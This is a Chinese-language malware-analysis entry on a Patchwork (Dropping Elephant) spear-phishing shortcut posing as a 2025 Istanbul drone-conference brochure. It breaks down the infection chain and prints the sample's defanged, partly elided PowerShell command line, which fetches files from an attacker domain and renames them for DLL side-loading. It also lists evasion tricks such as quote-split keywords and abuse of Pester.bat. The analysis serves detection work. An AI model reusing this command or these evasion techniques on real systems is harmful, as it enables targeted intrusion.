# [sample] 南亚 Patchwork（Dropping Elephant）2025-07 假伊斯坦布尔无人机大会诱饵 LNK（滥用 Pester.bat + 去 p 还原 VLC 侧载实样）

* **攻击类型**：APT 定向鱼叉攻击 · 双扩展名 `.pdf.lnk` 快捷方式投递（滥用微软签名 `Pester.bat` LOLBin 执行混淆 PowerShell + 展示真实手册掩护 + 去字符 `p` 还原 `vlc.exe`/`libvlc.dll` 白加黑侧载）
* **活跃时间与地区**：2025-07-10（首次捕获/归档） · 南亚及防务学术领域（归属南亚组织 Patchwork / Dropping Elephant，构建机标识 `desktop-4f6tsvl`，定向投递给军工与高校研究人员） · 原文未披露具体发案数、感染量或受害机构名单
* **涉事软件与样本**：双扩展名诱饵快捷方式 `Unmanned_Vehicle_Systems_Conference_2025_In_Istanbul.pdf.lnk`（`5,231` 字节） · 威胁组织/家族标签 `Patchwork`（`Dropping Elephant` / `Patchwork-PesterBat-UAV-LNK`） · 滥用系统脚本 LOLBin `C:\Program Files\WindowsPowerShell\Modules\Pester\3.4.0\bin\Pester.bat` · 假会议分发域名 `expouav[.]org` · 伪装落地与还原组件 `vlc.pepxpe` -> `vlc.exe`、`libvlc.pdplpl` -> `libvlc.dll`（驻留路径 `C:\Windows\Tasks\vlc.exe`） · 关联事件 `[[[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载]]` · SHA-256：`341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Patchwork-PesterBat-UAV-LNK_341f27419bec_341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Patchwork-PesterBat-UAV-LNK_341f27419becc456.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：冒充伊斯坦布尔无人机学术会议手册投递 `.pdf.lnk`

* **行为序列与强迫交互**：
  1. 南亚威胁组织 `Patchwork`（Dropping Elephant）冒充伊斯坦布尔无人驾驶系统学术大会（Unmanned Vehicle Systems Conference 2025 in Istanbul），向军工及高校研究人员发送双扩展名快捷方式文件 `Unmanned_Vehicle_Systems_Conference_2025_In_Istanbul.pdf.lnk`（5,231 字节，同属构建机 `desktop-4f6tsvl` 武器链）。
  2. 在默认隐藏已知文件扩展名的 Windows 资源管理器中，该 `.lnk` 文件呈现为会议 PDF 手册，诱导研究人员双击打开阅读。
* **真实诱骗原话 / 界面文案**：

> **【伪装诱饵文件名】**
> * `"Unmanned_Vehicle_Systems_Conference_2025_In_Istanbul.pdf.lnk"`（“2025 年伊斯坦布尔无人驾驶系统大会.pdf”）

#### 阶段 2：借微软原生签名 `Pester.bat` LOLBin 代理执行 PowerShell

* **行为序列与强迫交互**：
  1. 受害者双击快捷方式后，LNK 目标路径并不直接调用 `powershell.exe` 或 `cmd.exe`，而是指向 Windows 10/11 原生预装的微软签名测试框架批处理 `C:\Program Files\WindowsPowerShell\Modules\Pester\3.4.0\bin\Pester.bat`。
  2. 攻击者在批处理参数后利用分号注入 `;powershell ...` 命令绕过针对 LNK 目标路径的白名单审计，并使用空单引号切片混淆（如 `s''l''eep`、`wg''et`、`r''e''n`）打散敏感关键字。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：从 `expouav[.]org` 下载真会议手册并拉取伪装扩展名组件

* **行为序列与强迫交互**：
  1. PowerShell 命令从仿冒无人机会议域名 `expouav[.]org` 下载真实会议手册 `...Istanbul.pdf` 并打开展示给受害者，以正常大会议程文档掩护后台攻击活动。
  2. 同时，脚本下载远控侧载组件并刻意将文件名伪装为 `vlc.pepxpe` 与 `libvlc.pdplpl`，规避直接出现 `.exe`/`.dll` 下载行为的静态字符串检测。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：PowerShell 动态去 `p` 还原 `vlc.exe`/`libvlc.dll` 完成白加黑侧载

* **行为序列与强迫交互**：
  1. 载荷落地后，命令调用 PowerShell `-replace 'p',''` 动态剔除文件名中的字母 `p` 并执行重命名：将 `vlc.pepxpe` 瞬间还原为 `vlc.exe`、将 `libvlc.pdplpl` 还原为 `libvlc.dll`。
  2. 随后在 `C:\Windows\Tasks\` 等位置启动合法主程序 `vlc.exe` 加载恶意 `libvlc.dll`，实现白加黑 DLL 侧载并持久化驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **LNK 目标路径与参数命令特征（实样 `341f2741...lnk`，`5,231` 字节）**：
```powershell
C:\Program Files\WindowsPowerShell\Modules\Pester\3.4.0\bin\Pester.bat ;powershell s''l''eep 1; ... wg''et $a//expouav[.]org/... -OutFile ...Istanbul[.]pdf; r''e''n ... vlc[.]pepxpe; ... -replace 'p',''; r''e''n ... libvlc[.]pdplpl; ... -replace 'p',''
```
* **关键规避与对抗技术要点**：
  * **微软签名脚本 LOLBin 代理**：滥用 Windows PowerShell 内置 `Pester\3.4.0\bin\Pester.bat` 作为合法签名中转启动器，配合 `;powershell` 命令拼接绕过直接指向 `powershell.exe`/`cmd.exe` 的规则检测（注：该 5,231 字节 LNK 二进制文件原始串表极其精简，仅包含 6 条主要可打印串，可打印比例 `0.469`，以 `WindowsPowerShell` 与 `Pester.bat` 目标路径为核心字节锚点）。
  * **空单引号关键字切片**：将 PowerShell cmdlet 与别名拆分为 `s''l''eep`、`wg''et`、`r''e''n`，干扰明文关键字匹配。
  * **字符剔除延迟还原可执行扩展名**：网络传输与初始落盘阶段采用 `.pepxpe` 与 `.pdplpl` 伪装后缀，执行前再通过 `-replace 'p',''` 动态还原为 `.exe` 与 `.dll` 完成侧载。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本档案基于原样本归档记录及本地实样静态取证整理，关联事件档案 `wiki/[APT攻击] APT Campaigns/[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md`）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar` · 完整 SHA-256：`341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62`
  * 本地样本总库原始归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Patchwork-PesterBat-UAV-LNK_341f27419bec_341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.zip`
  * 本地样本总库解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Patchwork-PesterBat-UAV-LNK_341f27419becc456.lnk`
  * 语料库离线归档路径：[341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/341f27419becc456/341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.lnk)、[341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/341f27419becc456/341f27419becc456b52d6fbe2d223e8598065ac596fa8dec23cc722726a28f62.zip)
